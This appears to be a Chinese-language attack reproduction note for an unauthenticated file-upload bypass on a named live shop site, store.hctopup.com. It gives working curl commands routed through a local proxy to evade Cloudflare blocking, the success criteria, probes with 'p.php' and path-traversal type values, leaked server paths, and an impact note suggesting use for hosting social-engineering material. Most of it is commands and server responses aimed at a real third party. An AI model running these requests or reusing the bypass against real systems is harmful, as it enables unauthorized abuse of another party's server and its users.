# 前置条件
- BeikeShop / Laravel 虚拟商品商城；`FileController::store()` 挂在 shop 公开路由组，`UploadRequest::authorize()` 恒返回 true
- 零账号 / 零 Cookie / 零 CSRF
- 一个真实 PNG（或 jpg/jpeg/gif/webp/mp4）文件
- 直连目标常被 Cloudflare Host 名单拦成 403/146B，需要一个可用的出口代理（本环境 `http://127.0.0.1:17890`）

## Step 0 负控：同名路由的直连形态已被登录闸封住
```http
POST /files HTTP/1.1
Host: store.hctopup.com
（同 multipart body，无 Cookie）
→ HTTP/1.1 401
{"status":"fail","message":"Please login before uploading","data":[]}
```
`POST /index.php/files` 同样 401/69B；`POST /files` 去掉 CSRF 时 → `500 {"code":500,"message":"CSRF token mismatch."}`
→ 证明 `/files` 走 CSRF + 登录双层；匿名可达性只存在于 `/index.php` 前缀入口。

## Step 1 正控：匿名上传
```bash
curl -sk -x http://127.0.0.1:17890 \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -H 'Accept: application/json' \
  -H 'Referer: https://store.hctopup.com/' \
  -H 'Origin: https://store.hctopup.com' \
  -F 'file=@ok.png;type=image/png' \
  -F 'type=avatar' \
  https://store.hctopup.com/index.php/api/files
```
命中：
```http
HTTP/1.1 200 OK
{"status":"success","message":"Uploaded Success","data":{"url":"https://store.hctopup.com/upload/avatar/<32位随机>.png","value":"upload/avatar/<32位随机>.png"}}
```

## Step 2 回读证明真落盘
```bash
curl -sk -x http://127.0.0.1:17890 -o back.png -D - https://store.hctopup.com/upload/avatar/<32位随机>.png
# 200 / Content-Type: image/png / Content-Length: 75 / 正文与提交 PNG 逐字节一致
```
同一请求二次复现 → 同样 200 并返回新的随机文件名，稳定可复现。

## Step 3 边界（不夸大）
- **type 白名单**：`type=avatar` → 200；`type=hackdir` → 422 `The selected type is invalid.`；缺 `type` → 422 `The type field is required.`；`type=../../avatar` → 422 alpha_dash 规则
- **mime 白名单**：`x.jpg`（内容为 HTML，Content-Type: image/jpeg）→ 422 `The file must be a file of type: jpg, png, jpeg, gif, webp, mp4.`
- **脚本落地被封**：`p.php`（PNG 魔数内容，image/png）与 `p.php.png` → 500
  `{"code":500,"message":"is_dir(): open_basedir restriction in effect. File(/www/server/security/upload_block_queue) is not within the allowed path(s): (/www/wwwroot/store-pro.hctopup.com/:/tmp/store-pro)"}`
  → 宝塔 `upload_block_queue` 插件在落盘前拦截，不能升级为代码执行；该报错同时泄露真实 webroot、临时目录与插件绝对路径
- **大文件**：12.58MB → 500 `fread(): Read of 8192 bytes failed with errno=21 Is a directory`，应用层无 `max:` 配额但传输入口层崩溃，不能据此得出「任意体积」

## 判据
1. 零 Cookie / 零 CSRF 下 `POST /index.php/api/files` 返回 200 + `success` + `data.url`
2. 该 URL 匿名 GET 返回 200，内容与提交字节一致
3. 同一请求打 `/files` 必须 401（证明是 index.php 前缀旁路，而不是路由本身无鉴权）

## 常见失败原因
- 直连 403/146B：命中 CF Host 名单，换可用出口代理
- 误打 `/files` 或 `/index.php/files`：401
- 只伪造 MIME 而不改真实文件内容：mime 探测 422
- 期待 RCE：PHP/PHTML 被 `upload_block_queue` 拦成 500
- 缺 `type` 字段或用了未枚举值：422

## 影响边界
匿名公开文件投放 / 图床写面：可无限次托管通过 mime 探测的图片与视频，用于社工素材托管、探测业务白名单；不能落脚本、不能读数据，与获卡主线无直接连通。